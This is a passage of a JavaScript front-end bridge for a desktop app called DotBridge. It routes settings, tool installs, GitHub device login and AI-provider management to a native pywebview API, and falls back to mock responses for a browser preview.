        project_instructions_status: DotBridgeI18n.message("transfer", "project_rules", null, setupMock.language),
        project_instructions_files: instructionFiles(),
        device_save_dir: setupMock.device_save_dir || null,
        device_save_path: setupMock.device_save_dir || "/demo/files",
        backend: setupMock.choice_required ? null : setupMock.backend,
        choice_required: Boolean(setupMock.choice_required),
        auto_handoff_paused: mockAutoPaused,
        handoff_words: mockWords(),
        auto_handoff_used: mockState.groups.some(function (g) {
          return Boolean(g.auto_handoff && g.auto_handoff.on && g.auto_handoff.from.length);
        }),
        skip_notice: setupMockMsg(setupMock.language, "skip_notice")
      }));
    },

    setPreferences: function (values) {
      if (isPywebviewPresent()) {
        return callApi("client_set_preferences", [values]);
      }
      if (!values || typeof values !== "object" || !Object.keys(values).length
          || Object.keys(values).some(function (k) {
            return ["language", "default_workdir", "device_save_dir", "project_instructions",
              "global_instructions", "global_confirm", "group_list_quiet_open", "auto_handoff_paused", "handoff_words"].indexOf(k) === -1;
          })) {
        return Promise.resolve({ ok: false, error: previewText("preview.invalid_args") });
      }
      if (Object.prototype.hasOwnProperty.call(values, "language")) {
        var lang = values.language;
        if (lang !== "zh" && lang !== "en" && lang !== "ja") {
          return Promise.resolve({ ok: false, error: previewText("preview.language_unsupported") });
        }
        setupMock.language = lang;
        mockState.language = lang;
        writeStorage(LANG_KEY, lang);
        if (setupMock.github && setupMock.github.plaintext) {
          setupMock.github.error = setupMockMsg(lang, "plaintext_err");
        }
      }
      if (Object.prototype.hasOwnProperty.call(values, "project_instructions")) {
        if (typeof values.project_instructions !== "boolean") {
          return Promise.resolve({ok: false, error: setupMockMsg(setupMock.language, "invalid_argument")});
        }
        setupMock.project_instructions = values.project_instructions;
      }
      if (Object.prototype.hasOwnProperty.call(values, "global_instructions")) {
        // Turned on only with what the window showed (global_instructions_preview.confirm).
        if (typeof values.global_instructions !== "boolean"
            || (values.global_instructions === true) !== Object.prototype.hasOwnProperty.call(values, "global_confirm")) {
          return Promise.resolve({ok: false, error: setupMockMsg(setupMock.language, "invalid_argument")});
        }
        if (values.global_instructions && values.global_confirm !== "mock-confirm") {
          return Promise.resolve({ok: false, code: "preview_changed", error: previewText("preview.global_rules_changed")});
        }
        setupMock.global_instructions = values.global_instructions;
      }
      if (Object.prototype.hasOwnProperty.call(values, "device_save_dir")) {
        setupMock.device_save_dir = values.device_save_dir;
      }
      if (Object.prototype.hasOwnProperty.call(values, "group_list_quiet_open")) {
        if (typeof values.group_list_quiet_open !== "boolean") {
          return Promise.resolve({ok: false, error: setupMockMsg(setupMock.language, "invalid_argument")});
        }
        mockState.group_list_quiet_open = values.group_list_quiet_open;
      }
      if (Object.prototype.hasOwnProperty.call(values, "handoff_words")) {
        if (window.DotBridgeData.getQueryParam("words") === "fail") {
          return Promise.resolve({ok: false, error: setupMockMsg(setupMock.language, "invalid_argument")});
        }
        Object.keys(values.handoff_words).forEach(function (kind) {
          var own = values.handoff_words[kind];
          mockOwnWords[kind] = own === mockWords()["default"][kind] ? undefined : own;
        });
      }
      if (Object.prototype.hasOwnProperty.call(values, "auto_handoff_paused")) {
        if (typeof values.auto_handoff_paused !== "boolean" || autoPreset === "fail") {
          return Promise.resolve({ok: false, error: setupMockMsg(setupMock.language, "invalid_argument")});
        }
        mockAutoPaused = values.auto_handoff_paused;
      }
      if (Object.prototype.hasOwnProperty.call(values, "default_workdir")) {
        var wd = values.default_workdir;
        if (wd === null || wd === "") {
          setupMock.default_workdir = null;
        } else if (typeof wd !== "string" || !/^([A-Za-z]:[\\/]|\/)/.test(wd.trim()) || /invalid|missing|bad/i.test(wd)) {
          return Promise.resolve({ ok: false, code: "workdir_invalid", error: setupMockMsg(setupMock.language, "invalid_workdir") });
        } else {
          setupMock.default_workdir = wd.trim();
        }
      }
      return Promise.resolve({ ok: true, code: "ok" });
    },

    setupChooseFolder: function () {
      if (isPywebviewPresent()) {
        var apiPromise = waitForPywebviewApi();
        return apiPromise.then(function (api) {
          if (!api || typeof api.setup_choose_folder !== "function") {
            return { ok: false, unavailable: true, path: null };
          }
          try {
            return Promise.resolve(api.setup_choose_folder()).then(function (res) {
              if (!res || typeof res !== "object") {
                return { ok: false, path: null };
              }
              if (res.ok === false) {
                return { ok: false, path: null, error: res.error || "" };
              }
              var picked = (typeof res.path === "string" && res.path.trim()) ? res.path : null;
              return { path: picked };
            }, function (err) {
              var msg = err && err.message ? err.message : String(err || "");
              return { ok: false, path: null, error: msg };
            });
          } catch (err) {
            var msg = err && err.message ? err.message : String(err || "");
            return { ok: false, path: null, error: msg };
          }
        });
      }
      var samplePath = (setupMock && typeof setupMock.choose_folder_path === "string" && setupMock.choose_folder_path.trim())
        ? setupMock.choose_folder_path
        : null;
      return Promise.resolve({ path: samplePath });
    },

    setSetupBackend: function (id, confirmed) {
      var flag = confirmed === true;
      if (isPywebviewPresent()) {
        return callApi("client_set_backend", [id, flag]);
      }
      if (id === "none") {
        if (!flag) {
          return Promise.resolve({ ok: false, error: setupMockMsg(setupMock.language, "need_confirm") });
        }
        mockState.backend = setupMock.backend = "none";
        setupMock.choice_required = false;
        return Promise.resolve({ ok: true, message: setupMockMsg(setupMock.language, "no_ai_label") });
      }
      var info = buildSetupBackendOptions(setupMock);
      var match = info.options.find(function (o) { return o.id === id && o.available; });
      if (!match) {
        return Promise.resolve({ ok: false, error: setupMockMsg(setupMock.language, "invalid_backend") });
      }
      mockState.backend = setupMock.backend = id;
      setupMock.choice_required = false;
      return Promise.resolve({
        ok: true,
        message: setupMockMsg(setupMock.language, "backend_switched", match.label)
      });
    },

    setupStatus: function () {
      if (isPywebviewPresent()) {
        return callApi("client_setup_status", []);
      }
      var ghCopy = clone(setupMock.github);
      if (ghCopy.plaintext) {
        ghCopy.error = setupMockMsg(setupMock.language, "plaintext_err");
      }
      return Promise.resolve(clone({
        ok: true,
        ready: computeSetupReady(setupMock),
        project_folders: mockState.groups.map(mockFolderRow),
        python: setupMock.python,
        git: setupMock.git,
        gh: setupMock.gh,
        portable: setupMock.portable,
        github: ghCopy,
        identity: setupMock.identity,
        cli: setupMock.cli.map(function (c) { return Object.assign({}, c, {desktop_installed: desktopInstalled(c), ready: Boolean(c.installed && c.version && c.logged_in !== false)}); }),
        catalog: mockCatalog,
        supported: setupMock.cli.map(function (c) { return HANDOFF_LABELS[c.id + "-cli"].replace(/ CLI$/, ""); }),
        none_detected: !setupMock.handoff_options.length && !setupMock.cli.some(function (c) { return c.installed; }),
        api: localizeSetupProviders(setupMock),
        options: buildSetupBackendOptions(setupMock).options
      }));
    },

    setupInstall: function (tool, confirmed) {
      var flag = confirmed === true;
      if (isPywebviewPresent()) {
        return callApi("client_setup_install", [tool, flag]);
      }
      if (tool !== "git" && tool !== "gh") {
        return Promise.resolve({ ok: false, error: previewText("preview.invalid_args") });
      }
      if (!flag) {
        return Promise.resolve({ ok: false, error: setupMockMsg(setupMock.language, "need_confirm") });
      }
      if (setupMock.activeJob && !setupMock.activeJob.done) {
        return Promise.resolve({ ok: false, error: setupMockMsg(setupMock.language, "job_busy") });
      }
      setupMock.jobSeq += 1;
      var jobId = "mock-install-" + tool + "-" + setupMock.jobSeq;
      var pkg = setupMock[tool] && setupMock[tool].download;
      var totalBytes = pkg && pkg.size_mb ? Math.round(pkg.size_mb * 1024 * 1024) : 16 * 1024 * 1024;
      setupMock.activeJob = {
        kind: "install",
        job: jobId,
        tool: tool,
        tick: 0,
        total: totalBytes,
        done: false
      };
      return Promise.resolve({
        ok: true,
        job: jobId,
        done: false,
        phase: "starting"
      });
    },

    setupInstallPoll: function (job, cancel) {
      var wantCancel = cancel === true;
      if (isPywebviewPresent()) {
        return callApi("client_setup_install_poll", [job, wantCancel]);
      }
      var active = setupMock.activeJob;
      if (!active || active.kind !== "install" || active.job !== job) {
        return Promise.resolve({ ok: false, error: setupMockMsg(setupMock.language, "invalid_job") });
      }
      if (wantCancel && !active.done) {
        active.done = true;
        return Promise.resolve({
          ok: false,
          job: job,
          done: true,
          phase: "cancelled"
        });
      }
      active.tick += 1;
      var total = active.total;
      var dlTicks = setupMock.preset === "downloading" ? 6 : 3;
      if (active.tick <= dlTicks) {
        var frac = active.tick / (dlTicks + 0.4);
        return Promise.resolve({
          ok: true,
          job: job,
          done: false,
          phase: "download",
          received: Math.round(total * frac),
          total: total
        });
      }
      var stage = active.tick - dlTicks;
      if (stage === 1) {
        return Promise.resolve({ ok: true, job: job, done: false, phase: "verify", received: total, total: total });
      }
      if (stage === 2) {
        return Promise.resolve({ ok: true, job: job, done: false, phase: "extract", received: total, total: total });
      }
      if (stage === 3) {
        return Promise.resolve({ ok: true, job: job, done: false, phase: "check", received: total, total: total });
      }
      if (stage === 4) {
        return Promise.resolve({ ok: true, job: job, done: false, phase: "publish", received: total, total: total });
      }
      active.done = true;
      var pkg = setupMock[active.tool] && setupMock[active.tool].download;
      setupMock[active.tool] = {
        available: true,
        private: true,
        version: pkg ? pkg.version : (active.tool === "git" ? "2.56.1.windows.2" : "2.107.0"),
        release_date: pkg ? pkg.release_date : "2026-12-10",
        age_days: active.tool === "git" ? 13 : 3,
        update_recommended: false,
        download: pkg || null
      };
      return Promise.resolve({
        ok: true,
        job: job,
        done: true,
        phase: "done",
        tool: active.tool
      });
    },

    settingsGhStatus: function () {
      if (isPywebviewPresent()) return callApi("client_settings_gh_status", []);
      var gh = setupMock.github;
      var state = !setupMock.gh.available ? "missing" : gh.plaintext ? "insecure" : gh.offline ? "offline" :
        gh.invalid ? "invalid" : gh.logged_in ? "signed_in" : "signed_out";
      return Promise.resolve({ok: true, state: state, login: gh.login || null,
        can_logout: setupMock.portable, detail: gh.error});
    },

    settingsGhLogout: function (confirmed) {
      if (isPywebviewPresent()) return callApi("client_settings_gh_logout", [confirmed === true]);
      if (confirmed !== true || !setupMock.portable) {
        return Promise.resolve({ok: false, error: previewText("preview.invalid_args")});
      }
      if (setupMock.activeJob && !setupMock.activeJob.done) {
        return Promise.resolve({ok: false, error: setupMockMsg(setupMock.language, "job_busy")});
      }
      setupMock.github = {logged_in: false, login: null, plaintext: false};
      return Promise.resolve({ok: true});
    },

    setupGhLogin: function (confirmed, reauthenticate) {
      var flag = confirmed === true;
      if (isPywebviewPresent()) {
        return callApi("client_setup_gh_login", reauthenticate === true ? [flag, true] : [flag]);
      }
      if (!flag) {
        return Promise.resolve({ ok: false, error: setupMockMsg(setupMock.language, "need_confirm") });
      }
      if (!setupMock.git.available || !setupMock.gh.available || setupMock.github.offline || setupMock.github.plaintext) {
        return Promise.resolve({ok: false, error: setupMock.github.error || "Git / GitHub CLI"});
      }
      if (setupMock.activeJob && !setupMock.activeJob.done) {
        return Promise.resolve({ ok: false, error: setupMockMsg(setupMock.language, "job_busy") });
      }
      setupMock.jobSeq += 1;
      var jobId = "mock-gh-login-" + setupMock.jobSeq;
      setupMock.activeJob = {
        kind: "login",
        job: jobId,
        tick: 0,
        done: false
      };
      return Promise.resolve({
        ok: true,
        job: jobId,
        done: false,
        phase: "starting"
      });
    },

    setupGhPoll: function (job) {
      if (isPywebviewPresent()) {
        return callApi("client_setup_gh_poll", [job]);
      }
      var active = setupMock.activeJob;
      if (!active || active.kind !== "login" || active.job !== job) {
        return Promise.resolve({ ok: false, error: setupMockMsg(setupMock.language, "invalid_job") });
      }
      if (active.cancelled) {
        active.done = true;
        return Promise.resolve({ ok: false, job: job, done: true, phase: "cancelled", code: null, url: null });
      }
      active.tick += 1;
      if (active.tick > 4 && getQueryParam("gh_login") === "timeout") {
        // ?gh_login=timeout: nobody enters the code, and the backend gives up as it does after its wait.
        active.done = true;
        return Promise.resolve({ ok: false, job: job, done: true, phase: "failed", code: null, url: null,
          error: previewText("preview.gh_auth_timeout") });
      }
      if (active.tick <= 4) {
        return Promise.resolve({
          ok: true,
          job: job,
          done: false,
          phase: "device",
          code: "DOTBRIDGE-7429",
          url: mockHttps("github.com/login/device")
        });
      }
      if (active.tick === 5) {
        return Promise.resolve({
          ok: true,
          job: job,
          done: false,
          phase: "recheck",
          code: null,
          url: null
        });
      }
      active.done = true;
      setupMock.github = {
        logged_in: true,
        login: "mistfin",
        plaintext: false
      };
      if (!setupMock.identity || setupMock.identity.source === "missing") {
        setupMock.identity = {
          name: "mistfin",
          email: "42+mistfin@example.invalid",
          source: "github"
        };
      }
      return Promise.resolve(clone({
        ok: true,
        job: job,
        done: true,
        phase: "done",
        github: setupMock.github,
        identity: setupMock.identity
      }));
    },

    setupGhCancel: function () {
      if (isPywebviewPresent()) {
        return callApi("client_setup_gh_cancel", []);
      }
      var active = setupMock.activeJob;
      var running = Boolean(active && active.kind === "login" && !active.done);
      if (running) active.cancelled = true;
      return Promise.resolve({ ok: true, running: running });
    },

    setupOpenDesktop: function (backend) {
      if (isPywebviewPresent()) return callApi("client_setup_open_desktop", [backend]);
      return Promise.resolve({ok: setupMock.cli.some(function (c) { return c.id === backend; })});
    },

    setupOpenCli: function (backend, action, confirmed, expected) {
      var flag = confirmed === true;
      if (isPywebviewPresent()) {
        return callApi("client_setup_open_cli", [backend, action, flag, expected]);
      }
      if (["claude", "codex", "agy"].indexOf(backend) === -1 || ["install", "login"].indexOf(action) === -1) {
        return Promise.resolve({ ok: false, error: previewText("preview.invalid_args") });
      }
      if (!flag) {
        return Promise.resolve({ ok: false, error: setupMockMsg(setupMock.language, "need_confirm") });
      }
      var row = setupMock.cli.find(function (c) { return c.id === backend; });
      if (!row || !expected || expected !== row[action + "_command"] ||
          (action === "install" && row.missing && row.missing.length)) {
        return Promise.resolve({ok: false});
      }
      if (row) {
        if (action === "install") {
          row.installed = true;
          row.version = row.id === "claude" ? "2.1.4" : (row.id === "codex" ? "0.28.0" : "1.4.0");
          row.logged_in = row.id === "agy" ? null : false;
        } else if (action === "login") {
          row.installed = true;
          row.logged_in = row.id === "agy" ? null : true;
        }
      }
      return Promise.resolve({ ok: true });
    },

    apiBaseUrl: apiBaseUrl,

    apiList: function () {
      if (isPywebviewPresent()) return callApi("client_api_list", []);
      var tools = [];
      setupMock.cli.forEach(function (c) {
        tools.push({id: c.id, label: c.label, kind: "cli", installed: c.installed, logged_in: c.logged_in},
          {id: c.id, label: c.label, kind: "app", installed: desktopInstalled(c), logged_in: null});
      });
      return Promise.resolve(clone({ok: true, api: localizeSetupProviders(setupMock), catalog: mockCatalog, tools: tools}));
    },

    apiSave: function (entry, key) {
      if (isPywebviewPresent()) return callApi("client_api_save", [entry, key || null]);
      return Promise.resolve(mockRequest("save", entry, key));
    },

    apiDelete: function (id) {
      if (isPywebviewPresent()) return callApi("client_api_delete", [id]);
      var index = setupMock.providers.findIndex(function (p) { return p.id === id; });
      if (index < 0) return Promise.resolve({ok: false, error: previewText("preview.provider_unknown")});
      if (id === setupMock.backend) {
        mockState.backend = setupMock.backend = "none";
        setupMock.choice_required = true;
      }
      setupMock.providers.splice(index, 1);
      return Promise.resolve({ok: true});
    },

    apiTest: function (entry, key) {
      if (isPywebviewPresent()) return callApi("client_api_test", [entry, key || null]);
      return Promise.resolve(mockRequest("test", entry, key));
    },

    apiFetchModels: function (entry, key) {
      if (isPywebviewPresent()) return callApi("client_api_fetch_models", [entry, key || null]);
      return Promise.resolve(mockRequest("fetch", entry, key));
    }
  };

  // Keep preview result codes aligned with the native bridge. Pairing owns its code.
  Object.keys(DotBridgeData).forEach(function (name) {
    if (!/^(device[A-Z]|devices(Messages|Send|Choose)|projects?([A-Z])|openProjectFolder|openSetupWizard)/.test(name)) return;
    var call = DotBridgeData[name];
    DotBridgeData[name] = function () {
      var result = call.apply(this, arguments);
      if (isPywebviewPresent()) return result;
      return result.then(function (row) {
        if (!row || row.code) return row;
        var failure = name.startsWith("device") ? "device_failed" : "project_failed";
        return Object.assign({code: row.ok === false ? failure : row.path === null ? "cancelled" : "ok"}, row);
      });
    };
  });
  window.DotBridgeData = DotBridgeData;
})();
